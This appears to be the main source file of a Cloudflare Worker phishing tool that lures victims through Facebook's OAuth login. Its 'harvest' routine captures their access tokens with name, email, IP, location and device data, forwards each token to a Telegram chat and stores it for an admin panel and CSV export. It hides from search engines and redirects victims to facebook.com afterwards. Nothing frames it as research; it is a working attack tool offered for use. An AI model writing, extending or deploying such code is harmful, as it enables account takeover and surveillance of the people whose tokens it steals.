import { checkState, makeState, rnd, sha256 } from "./crypto";
import {
  clearCookie, deviceOf, geoOf, getCookie, html, ipOf, json,
  origin, safeRedirect, sessionCookie, telegram,
} from "./http";
import { adminPage, done, errorPage, esc, fragment, setupPage, type Row } from "./pages";
import type { Env } from "./types";

const GRAPH = "https://graph.facebook.com/v19.0";
const bucket = new Map<string, number>();
const THROTTLE_MS = 700;

interface Hit extends Row {
  profile: string;
}

async function harvest(
  req: Request, env: Env, token: string, ctx: ExecutionContext,
): Promise<{ rec: Hit; pic: string }> {
  const me = await fetch(
    `${GRAPH}/me?fields=id,name,email,picture.type(large)&access_token=${encodeURIComponent(token)}`,
  ).then((r) => r.json<Record<string, any>>()).catch(() => ({} as Record<string, any>));

  const id: string = me.id || "";
  const pic: string = me.picture?.data?.url || "";
  const ua = (req.headers.get("User-Agent") || "").slice(0, 300);

  const rec: Hit = {
    key: `${Date.now()}:${rnd(6)}`,
    time: new Date().toISOString().replace("T", " ").slice(0, 19),
    id,
    name: me.name || "",
    email: me.email || "",
    profile: id ? `https://facebook.com/${id}` : "",
    token,
    ip: ipOf(req),
    geo: geoOf(req, env),
    device: deviceOf(ua),
    ua,
    ref: (req.headers.get("Referer") || "").slice(0, 300),
    error: id ? "" : JSON.stringify(me).slice(0, 300),
  };

  const ttl = Number(env.KV_TTL || 0);
  ctx.waitUntil(
    env.HITS.put(`hit:${rec.key}`, JSON.stringify(rec), ttl > 0 ? { expirationTtl: ttl } : {}),
  );

  ctx.waitUntil(telegram(env,
    `<b>FB ID</b>\n<b>ID:</b> <code>${esc(id || "-")}</code>\n<b>Name:</b> ${esc(rec.name || "-")}\n` +
    `<b>Email:</b> ${esc(rec.email || "-")}\n<b>Geo:</b> ${esc(rec.geo)}\n` +
    `<b>IP:</b> ${esc(rec.ip)}\n<b>Device:</b> ${rec.device}\n\n` +
    `<code>${esc(token.slice(0, 2500))}</code>`, pic || undefined));

  return { rec, pic };
}

export default {
  async fetch(req: Request, env: Env, ctx: ExecutionContext): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    const to = safeRedirect(env.REDIRECT_AFTER, "https://www.facebook.com/");

    if (path === "/robots.txt") {
      return new Response("User-agent: *\nDisallow: /\n", {
        headers: { "Content-Type": "text/plain;charset=utf-8" },
      });
    }
    if (path === "/favicon.ico") return new Response(null, { status: 204 });
    if (path === "/healthz") {
      return json({ ok: true, oauth: !!env.FB_APP_ID, server_flow: !!env.FB_APP_SECRET });
    }

    const ip = ipOf(req);
    const last = bucket.get(ip) || 0;
    if (Date.now() - last < THROTTLE_MS) return new Response("slow down", { status: 429 });
    if (bucket.size > 5000) bucket.clear();
    bucket.set(ip, Date.now());

    /* ---------------------------------------------------------- start */
    if (path === "/") {
      if (!env.FB_APP_ID || !env.STATE_SECRET) {
        return html(setupPage(origin(req, env) + "/cb"));
      }

      const state = await makeState(env.STATE_SECRET);
      const verifier = rnd(48);
      const params = new URLSearchParams({
        client_id: env.FB_APP_ID,
        redirect_uri: origin(req, env) + "/cb",
        response_type: env.FB_APP_SECRET ? "code" : "token",
        scope: env.FB_SCOPE || "public_profile",
        state,
        display: deviceOf(req.headers.get("User-Agent") || "") === "mobile" ? "touch" : "page",
      });
      if (env.FB_APP_SECRET) {
        params.set("code_challenge", await sha256(verifier));
        params.set("code_challenge_method", "S256");
      }

      return new Response(null, {
        status: 302,
        headers: {
          Location: `https://www.facebook.com/v19.0/dialog/oauth?${params}`,
          "Set-Cookie": sessionCookie(`${state}|${verifier}`),
          "X-Robots-Tag": "noindex",
          "Cache-Control": "no-store",
        },
      });
    }

    /* ------------------------------------------------------- callback */
    if (path === "/cb") {
      const errDesc = url.searchParams.get("error_description");
      if (errDesc) return html(errorPage(errDesc));

      const state = url.searchParams.get("state") || "";
      if (!state || !(await checkState(env.STATE_SECRET, state))) {
        return html(errorPage("Bad or expired state. Open the link again."), 400);
      }
      const cookieState = getCookie(req, "s").split("|")[0];
      if (cookieState && cookieState !== state) {
        return html(errorPage("State mismatch. Open the link again."), 400);
      }

      const verifier = getCookie(req, "s").split("|")[1] || "";
      const code = url.searchParams.get("code");
      if (!code) return html(fragment(to));

      const body = new URLSearchParams({
        client_id: env.FB_APP_ID,
        redirect_uri: origin(req, env) + "/cb",
        code,
      });
      if (env.FB_APP_SECRET) body.set("client_secret", env.FB_APP_SECRET);
      if (verifier) body.set("code_verifier", verifier);

      const token = await fetch(`${GRAPH}/oauth/access_token`, { method: "POST", body })
        .then((r) => r.json<{ access_token?: string }>())
        .then((d) => d.access_token || null)
        .catch(() => null);

      if (!token) return html(errorPage("Could not exchange the code."));

      const { rec, pic } = await harvest(req, env, token, ctx);
      const res = html(done(rec.name, pic, to));
      res.headers.set("Set-Cookie", clearCookie());
      return res;
    }

    /* ------------------------------------------- implicit flow receiver */
    if (path === "/t" && req.method === "POST") {
      const form = new URLSearchParams(await req.text());
      const state = form.get("state") || "";
      if (!state || !(await checkState(env.STATE_SECRET, state))) {
        return json({ ok: false, why: "state" }, 400);
      }
      const token = form.get("access_token");
      if (!token) return json({ ok: false, why: "token" }, 400);
      const { rec } = await harvest(req, env, token, ctx);
      return json({ ok: !!rec.id, id: rec.id });
    }

    /* --------------------------------------------------------- admin */
    const key = url.searchParams.get("key") ||
      (req.headers.get("Authorization") || "").replace(/^Bearer\s+/i, "");
    const authorised = !!env.ADMIN_KEY && key === env.ADMIN_KEY;

    if (path === "/admin") {
      if (!authorised) return new Response("401", { status: 401 });
      const list = await env.HITS.list({
        prefix: "hit:", limit: 50,
        cursor: url.searchParams.get("cursor") || undefined,
      });
      const rows = (await Promise.all(list.keys.map(async (k) => {
        const raw = await env.HITS.get(k.name);
        return raw ? ({ key: k.name.replace("hit:", ""), ...JSON.parse(raw) } as Row) : null;
      }))).filter((r): r is Row => r !== null);
      return html(adminPage(rows.reverse(), list.cursor, key));
    }

    if (path === "/admin/delete" && req.method === "POST") {
      const form = new URLSearchParams(await req.text());
      if (!authorised || form.get("key") !== env.ADMIN_KEY) return json({ ok: false }, 401);
      await env.HITS.delete(`hit:${form.get("id")}`);
      return json({ ok: true });
    }

    if (path === "/api/latest") {
      if (!authorised) return json({ ok: false }, 401);
      const list = await env.HITS.list({ prefix: "hit:", limit: 1 });
      const raw = list.keys[0] ? await env.HITS.get(list.keys[0].name) : null;
      return json(raw ? JSON.parse(raw) : {});
    }

    if (path === "/api/export.csv") {
      if (!authorised) return json({ ok: false }, 401);
      const cols = ["time", "id", "name", "email", "geo", "ip", "device", "token"] as const;
      const list = await env.HITS.list({ prefix: "hit:", limit: 1000 });
      const rows = (await Promise.all(list.keys.map((k) => env.HITS.get(k.name))))
        .filter((r): r is string => r !== null);
      const csv = [cols.join(",")].concat(rows.map((raw) => {
        const o = JSON.parse(raw) as Record<string, unknown>;
        return cols.map((c) => `"${String(o[c] ?? "").replace(/"/g, '""')}"`).join(",");
      })).join("\n");
      return new Response(csv, {
        headers: {
          "Content-Type": "text/csv;charset=utf-8",
          "Content-Disposition": 'attachment; filename="hits.csv"',
          "X-Robots-Tag": "noindex",
        },
      });
    }

    return new Response("404", { status: 404 });
  },
};
